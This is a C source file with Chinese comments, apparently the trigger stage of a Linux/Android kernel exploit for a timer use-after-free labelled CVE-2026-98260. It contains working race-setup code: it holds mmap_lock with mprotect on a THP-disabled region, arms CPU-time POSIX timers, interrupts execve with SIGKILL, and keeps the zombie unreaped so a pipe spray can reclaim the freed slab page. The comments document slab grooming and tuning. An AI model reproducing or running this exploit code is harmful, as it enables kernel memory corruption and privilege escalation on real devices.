/*
 * CVE-2026-98260 触发层：P(leader) / B(exec 线程) / S(共享 mm 的兄弟进程)
 *
 * 与 64560 的纳秒级竞态不同，本漏洞的窗口由我们自己控制：
 *   1. B 建 CLOCK_THREAD_CPUTIME_ID 定时器并 arm（SIGEV_SIGNAL，节点入 task 级 SCHED 树）
 *   2. B execve -> de_thread 完成 exchange_tids（B 的 struct pid 被换给已死的 leader）
 *   3. SIGKILL 打断 exec_mmap 的 mmap_read_lock_killable -> begin_new_exec 失败
 *   4. do_exit -> exit_itimers：pid_task 返回 NULL 不 disarm，k_itimer 被释放但节点留树
 *   5. B 变 zombie 后我们不 wait4 -> 节点无限期残留 -> spray 抢这页
 *   6. wait4(B) -> release_task -> cleanup_timerqueue -> 对已释放节点 rb_erase
 */

/*
 * S 用 mprotect 占住 mmap_lock 写锁，B 的 exec_mmap 才会在 mmap_read_lock_killable
 * 上停下来。持锁越久撞上的概率越高：512MB 一轮只有 ~2.4ms，1GB 也只有 ~5ms，而
 * B 从 de_thread 返回到达 exec_mmap 要跨一次调度，经常落在两轮之间的空档里。
 *
 * 真正的放大器是关 THP：change_pte_range 里的 mprotect_folio_pte_batch 会把同一个
 * folio 的连续 PTE 一次跳过，1GB 匿名区被合成 2MB folio 之后只剩 512 组，单次
 * mprotect 缩到几百微秒。madvise(MADV_NOHUGEPAGE) 拆回 4KB 页，每页单独走一遍
 * pte_modify + 记账，单次持锁涨到几十毫秒。
 *
 * 多放几个 S 一起抢写锁反而更差：它们撞同一把 rwsem 互相阻塞，实际只有一个在跑，
 * 而 1GB VMA 被多个进程反复切会让 TLB shootdown 翻倍。所以这里只起一个。
 */
/*
 * 运行期旋钮：优先级 env > 文件 > 编译期默认，生效值和来源都打进日志。
 * 512MB 是实测折中：1GB 每条 lane 填充 870ms，512MB 只要 121ms；再降到 256MB
 * 虽然更快，但 mprotect 持锁窗口缩到 2.3ms，出现过「踩到了但写不落地」的半截。
 */
#define R98260_DEFAULT_BIG_MB 512
#define R98260_DEFAULT_S_COUNT 2
#define R98260_DEFAULT_SKIP_WARMUP 1
#define R98260_LANE_RETRY 3

/* bionic 的 sys/mman.h 未必带这个 flag（Linux 5.14+），没定义就自己补。 */
#ifndef MADV_POPULATE_WRITE
#define MADV_POPULATE_WRITE 22
#endif

static long r98260_big_mb = R98260_DEFAULT_BIG_MB;
static int r98260_s_count = R98260_DEFAULT_S_COUNT;
static int r98260_skip_warmup = R98260_DEFAULT_SKIP_WARMUP;
static const char *r98260_big_src = "default";
static const char *r98260_s_src = "default";
static const char *r98260_warmup_src = "default";

static int r98260_conf_long(const char *env, const char *path, long lo, long hi,
			    long *out, const char **src)
{
	const char *e = getenv(env);
	char buf[32];
	FILE *fp;
	long v;

	if (e && *e) {
		v = strtol(e, NULL, 10);
		if (v >= lo && v <= hi) {
			*out = v;
			*src = "env";
			return 1;
		}
	}
	fp = fopen(path, "r");
	if (!fp)
		return 0;
	if (fgets(buf, sizeof(buf), fp)) {
		v = strtol(buf, NULL, 10);
		if (v >= lo && v <= hi) {
			*out = v;
			*src = "file";
			fclose(fp);
			return 1;
		}
	}
	fclose(fp);
	return 0;
}

static void r98260_conf_init(void)
{
	long v;

	if (r98260_conf_long("XRING_BIG_MB", "/data/local/tmp/xring_big_mb", 64, 4096,
			     &v, &r98260_big_src))
		r98260_big_mb = v;
	if (r98260_conf_long("XRING_S_COUNT", "/data/local/tmp/xring_s_count", 1, 4,
			     &v, &r98260_s_src))
		r98260_s_count = (int)v;
	if (r98260_conf_long("XRING_SKIP_WARMUP", "/data/local/tmp/xring_skip_warmup", 0, 1,
			     &v, &r98260_warmup_src))
		r98260_skip_warmup = (int)v;
	printf("R98260_BIG_CONFIG mb=%ld source=%s\n", r98260_big_mb, r98260_big_src);
	printf("R98260_S_CONFIG count=%d source=%s\n", r98260_s_count, r98260_s_src);
	printf("CROSSCACHE_WARMUP skip=%d source=%s\n", r98260_skip_warmup, r98260_warmup_src);
}

#define R98260_BIG_SIZE ((size_t)r98260_big_mb << 20)
#define R98260_TIMER_SIGNO (SIGRTMIN + 3)
#define R98260_TIMER_COUNT 21 /* posix_timers_cache 一页 21 个对象 */
#define R98260_MAX_TIMERS 64
#define R98260_S_COUNT 1
#define R98260_S_STACK (128UL << 10)

static int r98260_timer_count = R98260_TIMER_COUNT;

struct r98260_shared {
	atomic_int l_tid;
	atomic_int b_tid;
	atomic_int p_ready;
	atomic_int timer_armed;
	atomic_int s_go;
	atomic_int s_stop;
	atomic_int exec_entered;
	atomic_int b_dead;
	atomic_int s_rounds;
	atomic_int s_enter;
	/* S 在 mprotect 里累计花了多少纳秒，用来算写锁占空比 */
	atomic_llong s_lock_ns;
	atomic_llong exec_start_ns;
};

struct r98260_ctx {
	struct r98260_shared *shared;
	unsigned char *big_area;
	size_t big_size;
	int timer_count;
	int s_slot; /* 每个 S 进程用自己的相位，避免彼此的 mprotect 变成空操作 */
};

static struct r98260_ctx r98260_ctx;
static timer_t r98260_timers[R98260_MAX_TIMERS];
static int r98260_timers_made;
/* 最近一次 r98260_launch 是否真的把 B 卡在了 exec_mmap 上（= 这一轮有 UAF） */
static int r98260_last_blocked;

static long long r98260_now_ns(void)
{
	struct timespec ts;

	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (long long)ts.tv_sec * 1000000000LL + ts.tv_nsec;
}

static int r98260_s_entry(void *arg)
{
	struct r98260_ctx *ctx = arg;
	struct r98260_shared *shared = ctx->shared;
	unsigned int round = 0;

	while (!atomic_load_explicit(&shared->s_go, memory_order_acquire))
		sched_yield();

	while (!atomic_load_explicit(&shared->s_stop, memory_order_relaxed)) {
		/*
		 * 进锁前先报数：B 要等的是「写锁已持有」，不是「刚放锁」。
		 * 报数和 mprotect 之间不能插任何延时 —— B 靠这个数推算进锁时刻，
		 * 一旦中间有随机延迟，B 睡醒时 S 可能还没进内核，直接穿过去。
		 */
		atomic_fetch_add_explicit(&shared->s_enter, 1, memory_order_seq_cst);
		/*
		 * 必须交替翻 RW / R：mprotect_fixup 在 newflags == vma->vm_flags 时
		 * 直接返回，只拿写锁不做 change_protection，持锁只剩几十微秒。
		 * 每圈都改一次真实权限，才会走完整条 change_protection 遍历。
		 * 每个 S 用不同的起始页错开，否则会被上游提前合并成同一个 no-op。
		 */
		{
			long long t0 = r98260_now_ns();
			int rc = mprotect(ctx->big_area +
						  (size_t)((round + (unsigned int)ctx->s_slot) & 3) * 0x1000,
					  ctx->big_size - 0x3000,
					  ((round + (unsigned int)ctx->s_slot) & 1) ? (PROT_READ | PROT_WRITE)
										   : PROT_READ);

			atomic_fetch_add_explicit(&shared->s_lock_ns, r98260_now_ns() - t0,
						  memory_order_relaxed);
			if (rc != 0) {
				printf("R98260_MPROTECT_FAIL phase=ro rounds=%d errno=%d\n",
				       atomic_load_explicit(&shared->s_rounds, memory_order_relaxed), errno);
				fflush(stdout);
				break;
			}
		}
		round++;
		atomic_fetch_add_explicit(&shared->s_rounds, 1, memory_order_relaxed);
	}
	return 0;
}

static void *r98260_b_entry(void *arg)
{
	struct r98260_ctx *ctx = arg;
	struct r98260_shared *shared = ctx->shared;
	sigset_t block;
	struct sigevent sev;
	struct itimerspec its;
	char *const argv[] = { "/proc/self/exe", "--exec-child", NULL };

	atomic_store_explicit(&shared->b_tid, (int)syscall(SYS_gettid), memory_order_release);

	sigemptyset(&block);
	sigaddset(&block, R98260_TIMER_SIGNO);
	pthread_sigmask(SIG_BLOCK, &block, NULL);

	memset(&sev, 0, sizeof(sev));
	sev.sigev_notify = SIGEV_SIGNAL;
	sev.sigev_signo = R98260_TIMER_SIGNO;
	memset(&its, 0, sizeof(its));
	its.it_value.tv_sec = 3600;

	for (int k = 0; k < ctx->timer_count && k < R98260_MAX_TIMERS; k++) {
		timer_t t;

		if (timer_create(CLOCK_THREAD_CPUTIME_ID, &sev, &t) != 0)
			break;
		if (timer_settime(t, 0, &its, NULL) != 0) {
			timer_delete(t);
			break;
		}
		r98260_timers[r98260_timers_made++] = t;
	}
	atomic_store_explicit(&shared->timer_armed, r98260_timers_made, memory_order_release);

	while (!atomic_load_explicit(&shared->s_go, memory_order_acquire))
		sched_yield();

	/*
	 * s_enter 在 mprotect 之前自增。S 从自增到真正拿到写锁要过一次系统调用
	 * 入口，B 从睡醒到 exec_mmap 同样要过 bprm_creds_from_file、de_thread
	 * 一长串，两者本来就基本同步。中间再插睡眠只会把相位推得不可控 ——
	 * 实测睡 0.5~1.7ms 时 blocked 只有 5%，不睡反而更高。
	 */
	{
		int r0 = atomic_load_explicit(&shared->s_enter, memory_order_seq_cst);
		long long deadline = r98260_now_ns() + 200000000LL;

		while (atomic_load_explicit(&shared->s_enter, memory_order_seq_cst) == r0 &&
		       r98260_now_ns() < deadline)
			;
	}

	atomic_store_explicit(&shared->exec_entered, 1, memory_order_release);
	atomic_store_explicit(&shared->exec_start_ns, r98260_now_ns(), memory_order_release);

	execv("/proc/self/exe", argv);
	return NULL;
}

static void r98260_run_p(void)
{
	struct r98260_ctx *ctx = &r98260_ctx;
	struct r98260_shared *shared = ctx->shared;
	pthread_t b_thread;
	int s_made = 0;

	atomic_store_explicit(&shared->l_tid, (int)syscall(SYS_gettid), memory_order_release);

	ctx->big_area = mmap(NULL, ctx->big_size, PROT_READ | PROT_WRITE,
			     MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
	if (ctx->big_area == MAP_FAILED) {
		printf("R98260_MMAP_FAIL errno=%d\n", errno);
		fflush(stdout);
		_exit(103);
	}
	/* 页必须真实落盘：mprotect 的耗时正比于存在的 PTE 数量，页没分配就跳过，
	 * 持锁时间会缩到几十微秒。MADV_POPULATE_WRITE 批量填比逐页写快一个数量级
	 * （实测 870ms → 121ms/lane）；老内核不支持就退回逐页，行为与原方案一致。 */
	if (madvise(ctx->big_area, ctx->big_size, MADV_POPULATE_WRITE) != 0) {
		for (size_t off = 0; off < ctx->big_size; off += 4096)
			ctx->big_area[off] = 1;
	}

	/*
	 * 关掉 THP：change_pte_range 里 mprotect_folio_pte_batch 会把同一个
	 * folio 的连续 PTE 一次跳过（一台 2MB folio 只算一次），1GB 折成 512
	 * 组之后单次 mprotect 只剩几百微秒。拆回 4KB 页才能让每一页都单独
	 * 走一遍 pte_modify + 记账，把写锁吃满。
	 */
	madvise(ctx->big_area, ctx->big_size, MADV_NOHUGEPAGE);

	/*
	 * S 的栈和 ctx 都单独 mmap：big_area 会被 mprotect 翻成只读，栈落在里面
	 * 就会在下一圈把自己踩死。
	 */
	for (int slot = 0; slot < r98260_s_count; slot++) {
		struct r98260_ctx *sctx;
		void *stack;
		pid_t s_pid;

		sctx = mmap(NULL, sizeof(*sctx), PROT_READ | PROT_WRITE,
			    MAP_SHARED | MAP_ANONYMOUS, -1, 0);
		stack = mmap(NULL, R98260_S_STACK, PROT_READ | PROT_WRITE,
			     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (sctx == MAP_FAILED || stack == MAP_FAILED) {
			printf("R98260_S_MMAP_FAIL slot=%d errno=%d\n", slot, errno);
			fflush(stdout);
			break;
		}
		*sctx = *ctx;
		sctx->s_slot = slot;
		/* clone 的栈指针从高地址往低长 */
		s_pid = clone(r98260_s_entry, (char *)stack + R98260_S_STACK,
			      CLONE_VM | CLONE_FS | CLONE_FILES | CLONE_SIGHAND | SIGCHLD, sctx);
		if (s_pid < 0) {
			printf("R98260_CLONE_FAIL slot=%d errno=%d\n", slot, errno);
			fflush(stdout);
			break;
		}
		s_made++;
	}
	if (!s_made) {
		printf("R98260_CLONE_FAIL s_made=0\n");
		fflush(stdout);
		_exit(104);
	}
	if (pthread_create(&b_thread, NULL, r98260_b_entry, ctx) != 0) {
		printf("R98260_PTHREAD_FAIL errno=%d\n", errno);
		fflush(stdout);
		_exit(105);
	}

	while (atomic_load_explicit(&shared->timer_armed, memory_order_acquire) <= 0)
		sched_yield();
	atomic_store_explicit(&shared->p_ready, 1, memory_order_release);

	/* leader 必须存活：de_thread 的 zap_other_threads 要亲手杀掉它 */
	for (;;)
		pause();
}

/* 等 /proc/<pid>/task/<tid> 消失 == exchange_tids 已完成 */
static int r98260_wait_tid_gone(pid_t pid, int tid, int timeout_ms)
{
	char path[96];
	long long deadline = r98260_now_ns() + (long long)timeout_ms * 1000000LL;

	snprintf(path, sizeof(path), "/proc/%d/task/%d", pid, tid);
	while (r98260_now_ns() < deadline) {
		if (access(path, F_OK) != 0)
			return 1;
	}
	return 0;
}

/*
 * 等 B 进入 D 态。D 态只可能是阻塞在 exec_mmap 的 mmap_read_lock_killable 上
 * （de_thread 已经过去），此时投递 SIGKILL 必定让它返回 -EINTR。
 * 光等 tid 消失不够：从 exchange_tids 到 exec_mmap 只有几微秒，信号还没到
 * 就已经 exec 成功了。
 */
static int r98260_proc_state(pid_t pid);

static int r98260_wait_blocked(pid_t pid, int timeout_ms)
{
	long long deadline = r98260_now_ns() + (long long)timeout_ms * 1000000LL;

	while (r98260_now_ns() < deadline) {
		if (r98260_proc_state(pid) == 'D')
			return 1;
	}
	return 0;
}

static int r98260_proc_state(pid_t pid)
{
	char path[64], buf[512];
	int fd;
	ssize_t n;
	char *p;

	snprintf(path, sizeof(path), "/proc/%d/stat", pid);
	fd = open(path, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return -1;
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return -1;
	buf[n] = '\0';
	p = strrchr(buf, ')');
	if (!p || p[1] != ' ')
		return -1;
	return (unsigned char)p[2];
}

static int r98260_wait_zombie(pid_t pid, int timeout_ms)
{
	long long deadline = r98260_now_ns() + (long long)timeout_ms * 1000000LL;

	while (r98260_now_ns() < deadline) {
		if (r98260_proc_state(pid) == 'Z')
			return 1;
	}
	return 0;
}

/*
 * 起一轮 P/B/S，把 B 推到 zombie（timer 节点已悬空）后返回 B 的 pid。
 * 失败返回 -1。调用者负责在 spray 之后 waitpid() 触发 cleanup_timerqueue。
 *
 * slab 布局：B 的 21 个 k_itimer 必须独占整页，页才会在释放后归还 buddy，
 * pipe spray 才有机会抢到它。做法是先用主进程的 timer 把 cache 现有空闲槽
 * 吃干净，逼 B 从新开的 slab 分配；B 分配完再放掉主进程那批，于是 B 所在
 * 的 slab 里除 B 自己以外全是已释放对象，B 一死整页就空。
 */
static pid_t r98260_launch(int timer_count, int timeout_ms)
{
	struct r98260_ctx *ctx = &r98260_ctx;
	struct r98260_shared *shared;
	pid_t pid;
	int b_tid;

	memset(ctx, 0, sizeof(*ctx));
	shared = mmap(NULL, sizeof(*shared), PROT_READ | PROT_WRITE,
		      MAP_SHARED | MAP_ANONYMOUS, -1, 0);
	if (shared == MAP_FAILED)
		return -1;
	memset(shared, 0, sizeof(*shared));
	ctx->shared = shared;
	ctx->big_size = R98260_BIG_SIZE;
	ctx->timer_count = timer_count;
	r98260_timers_made = 0;

	pid = fork();
	if (pid < 0) {
		munmap(shared, sizeof(*shared));
		return -1;
	}
	if (pid == 0)
		r98260_run_p();

	while (!atomic_load_explicit(&shared->p_ready, memory_order_acquire)) {
		if (r98260_proc_state(pid) == 'Z') {
			munmap(shared, sizeof(*shared));
			return -1;
		}
	}

	atomic_store_explicit(&shared->s_go, 1, memory_order_release);
	b_tid = atomic_load_explicit(&shared->b_tid, memory_order_acquire);

	if (!r98260_wait_tid_gone(pid, b_tid, 2000)) {
		printf("R98260_EXCH_TIMEOUT pid=%d tid=%d\n", pid, b_tid);
		fflush(stdout);
		kill(pid, SIGKILL);
		terminate_and_reap(pid, NULL);
		munmap(shared, sizeof(*shared));
		return -1;
	}

	{
		/*
		 * tid 消失说明 exchange_tids 走完，但只到这一步还不够：若 B 已经
		 * 冲过 exec_mmap，begin_new_exec 会在 1167 行自己调
		 * posix_cpu_timers_exit 把节点清掉，exit_itimers 到时候根本没东西
		 * 可漏。只有卡在 mmap_read_lock_killable 上被 SIGKILL 打断，
		 * begin_new_exec 才失败、节点才悬空。所以 blocked 是「这一轮有
		 * 没有 UAF」的判据，不是诊断信息。
		 */
		int blocked = r98260_wait_blocked(pid, 50);
		char st = r98260_proc_state(pid);

		printf("R98260_GATE pid=%d blocked=%d state=%c s_rounds=%d s_lock_us=%lld\n", pid, blocked,
		       st, atomic_load_explicit(&shared->s_rounds, memory_order_relaxed),
		       (long long)(atomic_load_explicit(&shared->s_lock_ns, memory_order_relaxed) / 1000));
		fflush(stdout);
		atomic_store_explicit(&shared->s_stop, 1, memory_order_release);
		if (!blocked) {
			/* exec 已经成功，节点被内核自己清干净了。硬发 SIGKILL 只是
			 * 得到一个普通僵尸，还要搭上一整轮 spray 的预算。 */
			terminate_and_reap(pid, NULL);
			munmap(shared, sizeof(*shared));
			r98260_last_blocked = 0;
			return -1;
		}
		r98260_last_blocked = 1;
	}

	kill(pid, SIGKILL);

	if (!r98260_wait_zombie(pid, timeout_ms)) {
		printf("R98260_ZOMBIE_TIMEOUT pid=%d\n", pid);
		fflush(stdout);
		kill(pid, SIGKILL);
		terminate_and_reap(pid, NULL);
		munmap(shared, sizeof(*shared));
		return -1;
	}

	/* 让 S 停下并退出，避免继续抢 mmap_lock 干扰后续 spray */
	atomic_store_explicit(&shared->s_stop, 1, memory_order_release);

	return pid;
}
